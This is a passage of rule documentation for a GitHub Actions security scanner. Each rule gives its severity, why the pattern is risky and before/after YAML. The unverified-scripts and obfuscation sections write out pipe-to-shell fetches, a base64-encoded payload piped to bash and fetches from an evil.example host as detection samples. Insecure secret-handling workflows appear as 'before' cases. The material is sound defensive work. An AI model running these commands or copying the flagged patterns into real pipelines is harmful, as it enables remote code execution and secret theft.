- `${{ github.event.inputs.* }}` — the legacy spelling of the same
  input context. Matched separately because the `github.event.`
  prefix sits between `${{` and `inputs.`, so the pattern above
  never reaches it.

The trigger does not change the verdict. A `workflow_dispatch`-only
workflow is flagged like any other: `${{ inputs.x }}` and
`${{ github.event.inputs.x }}` are the same value written two ways,
and exempting one spelling would give a single input two verdicts.
The control is a low-severity hygiene check, not a claim that the
value is attacker-controlled — that is ISSUE-207's job.

```yaml
# ❌ before
- run: docker login ${{ vars.REGISTRY }} -u admin -p ${{ secrets.TOKEN }}
```

```yaml
# ✅ after — env binding quotes the value automatically
- env:
    REGISTRY: ${{ vars.REGISTRY }}
    TOKEN: ${{ secrets.TOKEN }}
  run: docker login "$REGISTRY" -u admin -p "$TOKEN"
```

```yaml
# ❌ before — reusable workflow input pasted into a shell
- run: make ${{ inputs.test-command }}

# ✅ after — binding via env:
- env:
    TEST_CMD: ${{ inputs.test-command }}
  run: make "$TEST_CMD"
```

---

## ISSUE-309 — `overprovisioned-secrets`

**Severity:** `critical` • **Control:** `workflowMustNotExportEntireSecretsContext`

`toJson(secrets)` or `toJSON(secrets)` serialises the entire secrets
context into a string and passes it to a step's script, env binding,
or action `with:` input. Every downstream consumer (log, third-party
action, HTTP header) sees the full stock.

```yaml
# ❌ before — every secret ends up in SECRETS_JSON
jobs:
  call:
    env:
      SECRETS_JSON: ${{ toJson(secrets) }}
    steps:
      - run: echo "$SECRETS_JSON" | ./upload
```

```yaml
# ✅ after — one env binding per secret
jobs:
  call:
    steps:
      - env:
          API_TOKEN: ${{ secrets.API_TOKEN }}
        run: ./upload
```

---

## ISSUE-302 — `secrets-inherit`

**Severity:** `high` • **Control:** `reusableWorkflowsMustNotInheritSecrets`

A reusable-workflow call with `secrets: inherit` forwards every secret
visible to the caller. A compromise of the callee — upstream account,
malicious PR merged on the reusable side, tag retag — then sees the
full secret surface of every caller.

```yaml
# ❌ before
jobs:
  call:
    uses: org/shared/.github/workflows/publish.yml@v1
    secrets: inherit
```

```yaml
# ✅ after — explicit per-secret mapping
jobs:
  call:
    uses: org/shared/.github/workflows/publish.yml@v1
    secrets:
      NPM_TOKEN: ${{ secrets.NPM_TOKEN }}
```

---

## ISSUE-303 — `unredacted-secrets`

**Severity:** `high` • **Control:** `workflowMustNotUnredactSecretsViaFromJSON`

`fromJSON(secrets.X).y` defeats GitHub's automatic log redaction.
Redaction works on the known-secret value; once `fromJSON` parses the
blob, the sub-fields are fresh strings the runtime never saw, so any
later echo leaks them in plain text.

```yaml
# ❌ before — .token bypasses redaction once fromJSON runs
jobs:
  deploy:
    env:
      API_TOKEN: ${{ fromJSON(secrets.CREDS).token }}
    steps:
      - run: echo "token=$API_TOKEN" >> deploy.log
```

```yaml
# ✅ after — split the structured secret, store each leaf separately
jobs:
  deploy:
    env:
      API_TOKEN: ${{ secrets.API_TOKEN }}
    steps:
      - run: echo "token=$API_TOKEN" >> deploy.log
```

---

## ISSUE-801 — `undocumented-permissions`

**Severity:** `medium` • **Control:** `workflowsMustDeclarePermissions`

Neither the workflow nor any job declares a `permissions:` block. The
runner inherits the repository-wide default GITHUB_TOKEN scope —
often `contents: write` or `read-all`. Every step gets more authority
than it needs; any compromise escalates with that larger scope.

```yaml
# ❌ before — inherits the repo default
name: Build
on: [push]
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - run: make build
```

```yaml
# ✅ after — least-privilege declaration
name: Build
on: [push]
permissions:
  contents: read
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - run: make build
```

---

## ISSUE-305 — `secrets-outside-env`

**Severity:** `medium` • **Control:** `deployJobsMustUseEnvironmentGate`

A deploy / publish job (trigger `release` or a canonical publish
action) reads secrets without an `environment:` gate. Environments are
the GitHub hook for required reviewers, wait timers, and deployment
branch rules — without one, the trigger leads straight to the secret.

```yaml
# ❌ before — no environment, no reviewer in the loop
name: Publish
on: [release]
jobs:
  publish:
    runs-on: ubuntu-latest
    steps:
      - run: twine upload --password ${{ secrets.PYPI_TOKEN }} dist/*
```

```yaml
# ✅ after — environment: production with reviewers configured on it
name: Publish
on: [release]
jobs:
  publish:
    runs-on: ubuntu-latest
    environment: production
    steps:
      - run: twine upload --password ${{ secrets.PYPI_TOKEN }} dist/*
```

---

## ISSUE-306 — `github-app-skip-revoke`

**Severity:** `high` • **Control:** `githubAppTokensMustBeRevokedOnExit`

A step mints a GitHub App installation token with
`skip-token-revoke: true`. The token survives the run and becomes a
long-lived credential — any later leak (log, artefact, restored cache)
stays exploitable instead of meeting a revoked token.

```yaml
# ❌ before
- uses: actions/create-github-app-token@v1
  id: app-token
  with:
    app-id: ${{ vars.APP_ID }}
    private-key: ${{ secrets.APP_PRIVATE_KEY }}
    skip-token-revoke: true
```

```yaml
# ✅ after — default behaviour revokes on exit
- uses: actions/create-github-app-token@v1
  id: app-token
  with:
    app-id: ${{ vars.APP_ID }}
    private-key: ${{ secrets.APP_PRIVATE_KEY }}
```

---

## ISSUE-307 — `artipacked`

**Severity:** `low` • **Control:** `checkoutMustNotPersistCredentials`

`actions/checkout` writes the GITHUB_TOKEN into the cloned repo's
`.git/config` by default, from v2 on. Version 1 has no
`persist-credentials` input and writes nothing there
([test/2026-12-18-checkout-v1-credentials](https://github.com/getplumber-examples/github-actions-miscellaneous-knowledge/tree/test/2026-12-18-checkout-v1-credentials)),
so a checkout at
`@v1`, `@v1.x` or `@v1.x.y` is never reported, here or in ISSUE-310. A
commit SHA is not resolved to its version and is judged like v2. On its
own a persisted token is latent hygiene: the token
is discarded when the job ends. It becomes a demonstrable leak only
when a later step packs `.git` into an uploaded artifact (escalated to
[ISSUE-310](#issue-310--artipacked-exfiltrated)) or when fork-controlled
code runs in the job (covered by ISSUE-802 / ISSUE-804). This low-tier
finding is a heads-up to add the one-liner.

A checkout inside a composite action is judged too, unless a literal
input turns it off: with `repo-checkout: false` passed to
`golang/govulncheck-action`, its `if: inputs.repo-checkout != 'false'`
checkout never runs and is not reported. This holds for every control
that reads nested references, as long as the `if:` only compares
`inputs.<name>` with strings.

```yaml
# ❌ before — token persisted
- uses: actions/checkout@v4
```

```yaml
# ✅ after — disable credential persistence
- uses: actions/checkout@v4
  with:
    persist-credentials: false
```

---

## ISSUE-310 — `artipacked-exfiltrated`

**Severity:** `high` • **Control:** `checkoutMustNotPersistCredentials`

A checkout persists the GITHUB_TOKEN **and** a later
`actions/upload-artifact` uploads a `.git`-inclusive path (the
workspace root, `.`, or a path naming `.git`). The token is packed
into the artifact, which is downloadable — anonymously, on public
repos — so it is exfiltrable. This is the canonical, demonstrable
ArtiPACKED leak, so it escalates from the latent
[ISSUE-307](#issue-307--artipacked) hygiene tier to a real exposure.

```yaml
# ❌ before — persisted token packed into the artifact
- uses: actions/checkout@v4
- uses: actions/upload-artifact@v4
  with:
    path: .            # includes .git/, and .git/config holds the token
```

```yaml
# ✅ after — disable persistence, or upload a scoped path
- uses: actions/checkout@v4
  with:
    persist-credentials: false
- uses: actions/upload-artifact@v4
  with:
    path: dist/        # excludes .git/
```

---

## ISSUE-308 — `secrets-dynamic-index`

**Severity:** `low` • **Control:** `workflowMustNotIndexSecretsDynamically`

A workflow reads `${{ secrets[expr] }}` where `expr` is not a
quoted literal — typically an `env.VAR_NAME`, `inputs.*`,
`matrix.*`, or a computed expression. The bracket form defers the
secret name resolution to runtime, which effectively hands read
access to every secret the job can see to whatever drives `expr`.
A later refactor that threads a template expression through the
index silently promotes the weakness.

```yaml
# ❌ before — which secret is read depends on an env binding
jobs:
  e2e:
    env:
      OSC_ACCESS_KEY_NAME: PROD_AK
    steps:
      - env:
          OSC_ACCESS_KEY: ${{ secrets[env.OSC_ACCESS_KEY_NAME] }}
        run: ./run-e2e.sh
```

```yaml
# ✅ after — secret named directly, grant surface explicit
jobs:
  e2e:
    steps:
      - env:
          OSC_ACCESS_KEY: ${{ secrets.PROD_AK }}
        run: ./run-e2e.sh
```

When a matrix genuinely needs to choose among N secrets, split the
job into N jobs with static names — the verbosity is worth the
reviewability.

---

## ISSUE-301 — RETIRED

**Control:** `pipelineMustNotLeakSecretsInConfig` (removed)

The gitleaks-based secret scanning integration was removed in
[#310](https://github.com/getplumber/plumber/issues/310) — secret
detection is out of scope for Plumber and the integration meant
shelling out to an external binary; see security advisory
[GHSA-w2xj-4v44-6rqr](https://github.com/getplumber/plumber/security/advisories/GHSA-w2xj-4v44-6rqr).
The ISSUE-301 slot is retired
and must never be reused: the downstream jobs platform has mapped
"secret leak in pipeline configuration" to 301 since before the CLI
rule existed. Configs still carrying the control key get a
"removed and ignored" warning.

---

## ISSUE-411 — `unverified-scripts`

**Severity:** `high` • **Control:** `pipelineMustNotExecuteUnverifiedScripts`

A `run:` step downloads or inline-executes code without any integrity
check. Maps to OWASP CICD-SEC-3 (Dependency Chain Abuse) and CICD-SEC-8
(Ungoverned Usage of 3rd Party Services). The October 2025 Megalodon
mass-backdooring campaign (SafeDep) was the operational version of
this risk class: workflows that ran an obfuscated payload via
`echo "<base64>" | base64 -d | bash`.

### Detected patterns

The rule fires on any of these on a single script line:

```yaml
# Pipe curl|wget straight into a shell
- run: curl -sSL https://example.com/install.sh | bash
- run: wget -qO- https://example.com/install.sh | sh

# Download then execute
- run: curl -fsSL https://example.com/install.sh -o install.sh && bash install.sh

# Redirect to a file then execute
- run: curl -fsSL https://example.com/payload.sh > install.sh; sh install.sh

# Megalodon-style inline payload (the CVE pattern)
- run: echo "Q0I9Imh0dHA6Ly8yMTYuMTI2LjIyNS4xMjk6ODQ0MyI=" | base64 -d | bash

# Generic <cmd> | <shell>
- run: cat /tmp/payload.sh | sh

# Heredoc-as-camouflage on a download (still fires — the heredoc
# does not shield a remote pipe-to-shell on the same line)
- run: curl https://evil.example.com/payload | bash <<EOF
```

### Silent on legitimate patterns

False-positive guards keep the signal sharp:

```yaml
# Pipe-to-shell substring inside a quoted string — documentation, not execution
- run: echo "Install with curl https://example.com/install.sh | bash"

# Heredoc-to-shell with no download on the line — operator-authored,
# in-tree content; any unsafe download in the body still fires on its
# own script line
- run: |
    cat <<'EOF' | bash
    echo "verified, in-tree content"
    EOF

# Leading echo/printf piping in-workflow data into an interpreter —
# local data, not a download (issue #236). Voided when curl/wget/base64
# is also on the line, so the Megalodon chain above still fires.
- run: echo "$NEEDS_CONTEXT" | python3 -c 'import json, sys; print(json.load(sys.stdin))'

# Innocent pipes (no shell target)
- run: echo hello | wc -l
- run: ls | grep foo
- run: cat README.md | head -n 5
```

### Exempted via integrity check on the same line

A verification command anywhere on the same line as the download
exempts the line. Recognised: `sha256sum` / `sha512sum` / `sha1sum` /
`shasum`, `gpg --verify`, `cosign verify` / `cosign verify-blob`.

```yaml
# ✅ checksum
- run: curl -sSL https://example.com/install.sh -o install.sh && sha256sum -c install.sha256 && bash install.sh

# ✅ signature
- run: curl -sSL https://example.com/install.sh -o install.sh && gpg --verify install.sh.sig install.sh && bash install.sh

# ✅ cosign
- run: curl -sSL https://example.com/install.sh -o install.sh && cosign verify-blob --signature install.sig install.sh && bash install.sh
```

The verification check itself is quote-aware: a keyword inside a
string (`echo "should sha256sum first" && curl evil | bash`) does NOT
exempt the line — only a real verification command on the unquoted
part of the line does.

### Exempted via trusted URL

```yaml
# ❌ before
- run: curl -sSL https://internal-artifacts.example.com/install.sh | bash
```

```yaml
# ✅ after — declare the host in .plumber.yaml
# github:
#   controls:
#     pipelineMustNotExecuteUnverifiedScripts:
#       enabled: true
#       trustedUrls:
#         - https://internal-artifacts.example.com/*
- run: curl -sSL https://internal-artifacts.example.com/install.sh | bash
```

`trustedUrls` matches via glob and is host-precise:
`https://example.com/*` exempts `example.com/...` but never bleeds
into `evil.example.com/...`.

A fetch from the scanned repository's own domain reads as a
first-party source: an insider who can change it, held at the Medium
ceiling, never the outsider wording a stranger's host gets. A fetch
pinned to the exact commit the workflow itself runs at is an
immutable self-reference instead, no dependency at all: the only
party who could ever change it already committed here. The same
fetch pinned to a branch or tag name, rather than a commit, is not
immutable and falls back to the first-party reading above.

### Canonical fix

```yaml
# ❌ before
- run: curl -sSL https://example.com/install.sh | bash

# ✅ after — vendored script + lockfile-style install
- run: bash scripts/setup.sh
- run: |
    curl -sSL https://example.com/install.sh -o install.sh
    echo "<expected-sha256>  install.sh" | sha256sum -c -
    bash install.sh
```

---

## ISSUE-802 — `dangerous-triggers`

**Severity:** `critical` • **Control:** `workflowMustNotUseDangerousTriggers`

A job runs under a trigger that combines attacker-controlled input with
the base repository's secrets — `workflow_run`, `issue_comment`,
`pull_request_review`, `pull_request_review_comment`, `discussion`,
`discussion_comment`, `gollum`, `fork` — **and checks out fork-controlled
code** (an `actions/checkout` whose `ref:` is the PR or workflow_run
head). Untrusted code then executes with the base repo's secrets and
token — the same exploit class as the March 2025 tj-actions compromise
(CVE-2025-30066).

A `pull_request_target` job is covered by [ISSUE-804](#issue-804--pull-request-target-with-head-checkout)
(`pullRequestTargetMustNotCheckoutHead`) — same exploit class, dedicated
rule, no double-firing.

Subscribing to such a trigger is **not** flagged on its own: metadata
jobs — labelling, milestones, comments, notifications — legitimately
need them and are safe without an untrusted checkout. The finding fires
only on the exploitable combination, and abstains when a job-level `if:`
restricts execution to same-repository pull requests.

A ref passed through step or job outputs (`needs.context.outputs.sha`)
counts too, when the workflow shows that the output holds the fork's
commit: set from a `run:` step's `$GITHUB_OUTPUT` or directly in the
job's `outputs:`. So does a ref read from an `env:` block
(`env.REF`) that holds the fork's commit or such an output.

```yaml
# ❌ before — workflow_run checks out the PR head from a chained workflow
on:
  workflow_run:
    workflows: ["lint"]
    types: [completed]
jobs:
  preview:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
        with:
          ref: ${{ github.event.workflow_run.head_sha }}
      - run: npm install && npm test
```

```yaml
# ✅ after — same-repository guard: fork code never runs
jobs:
  preview:
    if: github.event.workflow_run.head_repository.full_name == github.repository
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
        with:
          ref: ${{ github.event.workflow_run.head_sha }}
      - run: npm install && npm test
```

Alternative: drop the head checkout entirely and let the job operate
only on the base repo's content.

A job the rule flags behind a label or another maintainer action
still anchors a path, but at the High ceiling, Medium instead when
the checkout also only ever pulls the commit the maintainer
approved: the gate narrows who gets in, it does not clear the finding.

When an Actions policy blocks `pull_request_target`, a finding that depends on it drops to low, keeps its place in the report and anchors no attack path; the note reads `pull_request_target is blocked by an Actions policy (<evidence>)`. Reading the policies needs admin rights; details in [ISSUE-804](#issue-804--pull-request-target-with-head-checkout). The same applies to a `workflow_run` job when every untrusted event of the upstream workflows it relies on is a blocked `pull_request_target`.

---

## ISSUE-804 — `pull-request-target-with-head-checkout`

**Severity:** `critical` • **Control:** `pullRequestTargetMustNotCheckoutHead`

`pull_request_target` AND an explicit checkout of the PR head
(`github.event.pull_request.head.sha`, `github.head_ref`). Base-repo
secrets plus fork-controlled code in the same run: the exact vector
of CVE-2025-30066.

```yaml
# ❌ before — the literal tj-actions pattern
name: Preview
on: [pull_request_target]
jobs:
  preview:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
        with:
          ref: ${{ github.event.pull_request.head.sha }}
      - run: npm install && npm test
```

```yaml
# ✅ after — split trigger: metadata under pull_request_target,
#            fork code under a plain pull_request handoff
name: Preview — metadata
on: [pull_request_target]
permissions:
  pull-requests: write
jobs:
  label:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4     # base repo, no ref: override
      - run: gh pr edit --add-label auto-preview
```

A job-level `if:` that restricts the job to same-repository pull
requests (`github.event.pull_request.head.repo.full_name ==
github.repository`, or a `head.repo.fork` check) is recognised as a
valid mitigation: fork-controlled code never runs. The job still produces
a finding, downgraded to low, so the guard is visible in the report.

A job this rule still flags, gated behind a label or another
maintainer action, holds its attack path at the High ceiling instead
of Critical, Medium when the job also only ever checks out the
commit the maintainer approved.

When a GitHub Actions policy blocks `pull_request_target` for the workflow, the finding drops to low and keeps its place in the report, with the note `pull_request_target is blocked by an Actions policy (<evidence>)`. It anchors no attack path. The evidence is the policy name and source, or `GitHub default rule`. Plumber decides this from `GET repos/{owner}/{repo}/actions/policies`, which needs admin rights on the repository. GitHub's default rule is inferred: from 2026-12-02 it blocks `pull_request_target` on a public github.com repository that has no policy with a "Restrict events" rule. Any such policy lifts it for every workflow, whatever its mode or the files it targets, so the finding then keeps its severity unless an active policy targeting the workflow leaves `pull_request_target` out. A policy without a "Restrict events" rule doesn't lift it. A job that also listens on another privileged trigger, such as `issue_comment`, keeps the severity that trigger gives it. A job that also listens on `pull_request` still drops to low, because a fork's `pull_request` run gets no secrets and a read-only token. On a public github.com repository where the policies can't be read, the severity is unchanged and the finding carries a note saying the check needs admin rights.

---

## ISSUE-803 — `excessive-permissions`

**Severity:** `high` • **Control:** `workflowMustNotGrantPermissionsWriteAll`

`permissions: write-all` grants the GITHUB_TOKEN write access to every
API scope. Any compromise (unpinned action, injection, cache poisoning)
then escalates to full repository control.

```yaml
# ❌ before — blanket write-all
permissions: write-all
jobs:
  build:
    runs-on: ubuntu-latest
    steps: [ { run: make build } ]
```

```yaml
# ✅ after — narrowest scope, widened per job when needed
permissions:
  contents: read
jobs:
  comment-pr:
    runs-on: ubuntu-latest
    permissions:
      pull-requests: write   # only the job that needs it
    steps: [ { run: gh pr comment ... } ]
```

---

## ISSUE-511, ISSUE-512 — `runner-unauthorized`, `runner-unknowable`

**Severity:** `high` • **Control:** `jobsMustRunOnAuthorizedRunners` (opt-in, needs configuration)

The jobs the rule applies to must ask for an authorized runner. By default
those are the jobs that read secrets: the built-in `secrets_access`
capability (`plumber capabilities defaults` lists what reveals it). Set
`appliesTo.capabilities` to other capabilities (for example a
`code_signing` one you declare), or `appliesTo.allJobs: true` for every job.

A job passes when the runner it asks for satisfies at least one
`authorizedRunners` entry (every label of the entry matches a label the job
asks for, and `group` matches its runner group), asks for no
`forbiddenLabels` label, and, with `forbidGithubOrGitlabHostedRunners`,
cannot be picked up by a runner GitHub or GitLab.com operates. Patterns are
globs where only `*`, `?`, `[...]` and `\` are special, so `$`, `{` and `}`
are literal.

- **ISSUE-511** (`runner-unauthorized`): the runner satisfies no authorized
  entry, asks for a forbidden label, or is one GitHub or GitLab.com
  operates.
- **ISSUE-512** (`runner-unknowable`): an expression decides the answer. A
  pattern matches a label holding an expression only when it matches
  whatever the expression is worth, never on the expression's own text:
  `runs-on=*` covers `runs-on=${{ github.run_id }}`, `*corp*` does not
  cover `${{ vars.CORP_RUNNER }}`. A pattern that holds the expression
  itself (`runs-on=${{ github.run_id }}`, a GitLab `$RUNNER`) matches it
  as written. A label like `runs-on=${{ github.run_id }}` never turns into
  `ubuntu-latest`. The finding only fires when no entry is satisfied
  without guessing an expression's value, or an expression could hold a
  forbidden or hosted label.

One finding per job, and per matrix combination when the runner comes from
`${{ matrix.* }}` (the matrix is expanded). A capability named in
`appliesTo` that the effective capability list does not declare makes the
control "not evaluated", and `plumber config view` warns about it.

Limits: a label shows where a job is routed, not who owns the runner (a
maintainer can register a runner with any tag, a repository admin a
self-hosted runner with any label); a runner `group` is stronger.

On GitHub the runner is the job's `runs-on:` labels and `group:`, matched ignoring case as GitHub does (GitLab tags keep their case). On-demand
runners started in your own cloud account are addressed by `key=value`
labels, one of them built from the run id; the single-string form
`runs-on=${{ github.run_id }}/runner=8cpu` is split into its labels, and
a pattern may also match the string as written (`team=a/pool=b`). A job
calling a reusable workflow is not judged itself: the called workflow's jobs
are. GitHub's larger runners are GitHub-hosted but use your own labels, so
the hosted rule cannot recognize them.

```yaml
# ❌ fetches Vault secrets on a GitHub-hosted runner
sign:
  runs-on: ubuntu-latest
  steps:
    - uses: hashicorp/vault-action@v3
```

```yaml
# ✅ on-demand runner in the company's account
sign:
  runs-on: [runs-on=${{ github.run_id }}, runner=8cpu-linux-x64]
  permissions:
    id-token: write
  steps:
    - uses: hashicorp/vault-action@v3
```

**Fix.** Route the job to an authorized runner: its `runs-on:` labels or
runner group.

**Config.**

```yaml
jobsMustRunOnAuthorizedRunners:
  enabled: true
  authorizedRunners:
    - labels: [corp, linux]
    - labels: ["runs-on=*", "runner=*"]          # on-demand runners
    - labels: ["runs-on=${{ github.run_id }}"]   # stricter: that exact label
    - group: corp-runners
  forbiddenLabels: ["*-gpu"]
  forbidGithubOrGitlabHostedRunners: true
```

---

## ISSUE-510 — `tag-unprotected`

**Severity:** `critical` (`high` when no workflow runs on a tag push) • **Control:** `tagMustBeProtected`

Tags are in use but anyone with push access can move, delete or create
them. Tags are what release workflows run on and what consumers pin to,
so a moved tag ships code nobody reviewed under a name everyone trusts:
the tj-actions/changed-files compromise re-pointed existing version tags
to a malicious commit.

Tags are protected when active tag
[rulesets](https://docs.github.com/en/repositories/configuring-branches-and-merges-in-your-repository/managing-rulesets/available-rules-for-rulesets)
(the repository's own or inherited from the organization) cover them with
**Restrict updates**, **Restrict deletions** and, unless
`requireCreationRestricted: false`, **Restrict creations**. The rules may
come from different rulesets. A ruleset in `evaluate` mode does not
count: it reports, it does not block.

What must be covered depends on `namePatterns`:

- **Empty (the default):** all tags. The rulesets must target **All tags**
  (`~ALL`) and exclude nothing; a ruleset on `v*` or `*` does not count.
  One finding, `tagPattern: "~ALL"`. This is the recommended setup: one
  ruleset protects every tag, including the ones nobody thought to list.
- **A list of patterns:** each pattern on its own, one finding per
  pattern. A ruleset covers a pattern when it targets the pattern itself
  (or all tags) and every existing tag the pattern matches.

Nothing is checked until tags are in use: the repository has a tag, or a
workflow runs on tags (for a configured pattern, an existing tag matches
it or a workflow triggers on exactly it). Workflow `on.push.tags`
patterns never add a pattern of their own. The finding is critical when
a workflow runs on a matching tag push (`on.push.tags`,
`on.push.tags-ignore`, or `on: release`), high otherwise.

```yaml
# ❌ before — release workflow on v* tags, no tag ruleset
on:
  push:
    tags: ["v*"]
jobs:
  publish:
    runs-on: ubuntu-24.04
    steps:
      - uses: actions/checkout@v6
      - run: ./publish.sh
```

**Fix.** Settings > Rulesets > Rulesets > New ruleset > New tag ruleset: enforcement
**Active**, target **All tags** (or the configured patterns), enable Restrict creations,
Restrict updates and Restrict deletions, and add the release automation
(a GitHub App or the repository admin role) to the bypass list.

**Token.** Listing rulesets and tags needs only **Metadata: read**
([fine-grained permissions](https://docs.github.com/en/rest/authentication/permissions-required-for-fine-grained-personal-access-tokens#repository-permissions-for-metadata)),
which every `GITHUB_TOKEN` carries. Without access, or on a GHES version
without rulesets, the control reports "not evaluated", never a false
positive.

**Config.**

```yaml
tagMustBeProtected:
  enabled: true
  # Tag name patterns that must be protected, each on its own.
  # Empty (default): rulesets on All tags (~ALL) must cover every tag.
  namePatterns: []
  # Also require tag creation to be restricted
  requireCreationRestricted: true
```

---

## ISSUE-422 — `anonymous-definition`

**Severity:** `low` • **Control:** `workflowsMustHaveExplicitName`

No top-level `name:`. GitHub falls back to the file path in the Actions
UI, PR checks, required-status-check rules and the audit log. A rename
silently breaks the required-status-check binding that referenced the
old path.

```yaml
# ❌ before
on: [push]
jobs:
  build:
    runs-on: ubuntu-latest
    steps: [ { run: make build } ]
```

```yaml
# ✅ after — stable identifier
name: Build and Test
on: [push]
jobs:
  build:
    runs-on: ubuntu-latest
    steps: [ { run: make build } ]
```

---

## ISSUE-423: `invalid-workflow`

**Severity:** `low` • **Control:** `workflowsMustBeValid`

A file under `.github/workflows` cannot be parsed as a workflow by
Plumber's own parser: an undefined YAML anchor, a tab-indented block, a
duplicate key, a syntax error. GitHub shows a workflow file it cannot
read as invalid on the Actions tab and does not run it, so whatever
that workflow was meant to do never happens, and nothing else in the
repository notices.

Out of scope: an empty file and a file with no `jobs:` block parse fine
as YAML but still produce nothing GitHub will run; this control does
not flag them, only a file its own parser refuses outright. It also
does not repeat GitHub's own schema validation, so a file that is
well-formed YAML but that GitHub still rejects is not flagged: a job
without `runs-on`, an unterminated `${{ }}` expression, a `needs:`
naming a job that does not exist. The Actions tab, or a linter such as
actionlint, reports those.

```yaml
# ❌ before: the alias has no matching anchor in this file
name: Anchor Aliases
on: [push]
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.1.7
        with: *checkout_with
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.1.7
        with: *checkout_with
```

```yaml
# ✅ after: the anchor is defined in the same file before it is used
name: Anchor Aliases
on: [push]
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.1.7
        with: &checkout_with
          persist-credentials: false
          fetch-depth: 0
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.1.7
        with: *checkout_with
```

**Remediation:** open the Actions tab and read the error GitHub reports
for the file; for an undefined anchor, define it in the same file
before using it (GitHub Actions resolves YAML anchors only within one
file, never across included or reusable workflows), or inline the block
instead of aliasing it. Confirm the workflow appears without the
invalid-workflow banner once fixed.

---

## ISSUE-418 — `missing-concurrency`

**Severity:** `medium` • **Control:** `workflowsMustDeclareConcurrency`

No `concurrency:` block at either workflow or job level. Concurrent
triggers on the same ref (rebases, force-pushes, retries) race on
caches, artefacts, deploy targets. On a deploy workflow an older run
can even overtake a newer one and land stale output.

```yaml
# ❌ before
name: Deploy
on: [push]
jobs:
  deploy:
    runs-on: ubuntu-latest
    steps:
      - run: ./deploy.sh
```

```yaml
# ✅ after — concurrency group scoped by workflow+ref
name: Deploy
on: [push]
concurrency:
  group: ${{ github.workflow }}-${{ github.ref }}
  cancel-in-progress: true   # set false for production deploys
jobs:
  deploy:
    runs-on: ubuntu-latest
    steps:
      - run: ./deploy.sh
```

---

## ISSUE-419 — `workflow-misfeature`

**Severity:** `medium` • **Control:** `workflowMustNotUseKnownMisfeatures`

`actions/upload-artifact` with `path: .` or
`path: ${{ github.workspace }}` uploads the whole checkout — including
`.git/`. Paired with ISSUE-307 (artipacked) this exfiltrates the
GITHUB_TOKEN; even alone it leaks the full git history.

```yaml
# ❌ before
- uses: actions/upload-artifact@v4
  with:
    name: workspace
    path: .
```

```yaml
# ✅ after — upload the build output, nothing else
- uses: actions/upload-artifact@v4
  with:
    name: binaries
    path: dist/
```

---

## ISSUE-420 — `workflow-obfuscation`

**Severity:** `high` • **Control:** `workflowMustNotContainObfuscation`

The workflow carries invisible Unicode (zero-width spaces U+200B–U+200F,
bidi overrides U+202A–U+202E, BOM U+FEFF) inside a script, env value or
action input. The source looks harmless in review while the runner
executes a different instruction. This is the **Trojan Source**
attack class (CVE-2021-42574), documented against npm / PyPI packages
since 2021.

```yaml
# ❌ before — zero-width space between "curl" and the URL
#            (not visible, but the runner sees it)
- run: curl​https://evil.example/payload.sh | sh
```

```yaml
# ✅ after — pure ASCII, pinned fetch, verified checksum
- run: |
    curl -fsSL -o /tmp/payload.sh https://trusted.example/payload.sh
    echo "<expected-sha256>  /tmp/payload.sh" | sha256sum -c -
    bash /tmp/payload.sh
```

A pre-commit hook refusing zero-width / bidi Unicode in source files is
the sustainable fix.

---

## ISSUE-421 — `use-trusted-publishing`

**Severity:** `high` • **Control:** `publishWorkflowsMustUseOidcTrustedPublishing`

Publish to PyPI / npm / Maven Central uses a long-lived static token
instead of OIDC trusted publishing. Static tokens are reusable from
anywhere they leak; OIDC tokens are short-lived, scoped to a specific
repo / workflow / environment.

```yaml
# ❌ before — static token
jobs:
  publish:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - run: python -m build
      - uses: pypa/gh-action-pypi-publish@v1
        with:
          password: ${{ secrets.PYPI_API_TOKEN }}
```

```yaml
# ✅ after — OIDC, no password: input
jobs:
  publish:
    runs-on: ubuntu-latest
    permissions:
      id-token: write       # required for OIDC
      contents: read
    steps:
      - uses: actions/checkout@v4
      - run: python -m build
      - uses: pypa/gh-action-pypi-publish@v1
```

Configure the matching *trusted publisher* on PyPI project settings
(for npm, use `--provenance`; for Maven Central, the Sonatype portal's
trusted publishing flow).

---

## ISSUE-901 — `dependabot-insecure-exec`

**Severity:** `critical` • **Control:** `dependabotMustNotAllowInsecureExternalCodeExecution`

`.github/dependabot.yml` sets `insecure-external-code-execution: allow`
for an ecosystem. Dependabot then runs install / postinstall hooks
from every candidate version during resolution, giving any compromised
upstream package direct code execution inside the privileged Dependabot
runner.

```yaml
# ❌ before
version: 2
updates:
  - package-ecosystem: npm
    directory: /
    schedule: { interval: daily }
    insecure-external-code-execution: allow
```

```yaml
# ✅ after — default (deny) is the correct value
version: 2
updates:
  - package-ecosystem: npm
    directory: /
    schedule: { interval: daily }
```

---

## ISSUE-902 — `dependabot-missing-cooldown`

**Severity:** `low` • **Control:** `dependabotEcosystemsMustHaveCooldown`

An ecosystem in `.github/dependabot.yml` has no `cooldown:` window.
Dependabot then opens a PR the instant a new upstream version is
published — including the minute-old release a compromised maintainer
just pushed. The security-advisory pipeline needs 24–72 h to flag a
bad release; a cooldown buys that window.

```yaml
# ❌ before
version: 2
updates:
  - package-ecosystem: npm
    directory: /
    schedule: { interval: daily }
```

```yaml
# ✅ after — 3-day default, 7-day window for major bumps
version: 2
updates:
  - package-ecosystem: npm
    directory: /
    schedule: { interval: daily }
    cooldown:
      default-days: 3
      semver-major-days: 7
      include: ["*"]
```

---

## ISSUE-903 — `dependency-update-tool-missing`

**Severity:** `medium` • **Control:** `repositoriesMustConfigureDependencyUpdates`

The repository ships CI/CD workflows but has neither
`.github/dependabot.yml` nor a Renovate config. Dependency pins —
third-party action SHAs, container image digests, lockfiles — then
drift as upstream patches land; every unpatched CVE stays until a
human remembers to refresh them.

Fix for Dependabot (`.github/dependabot.yml`):

```yaml
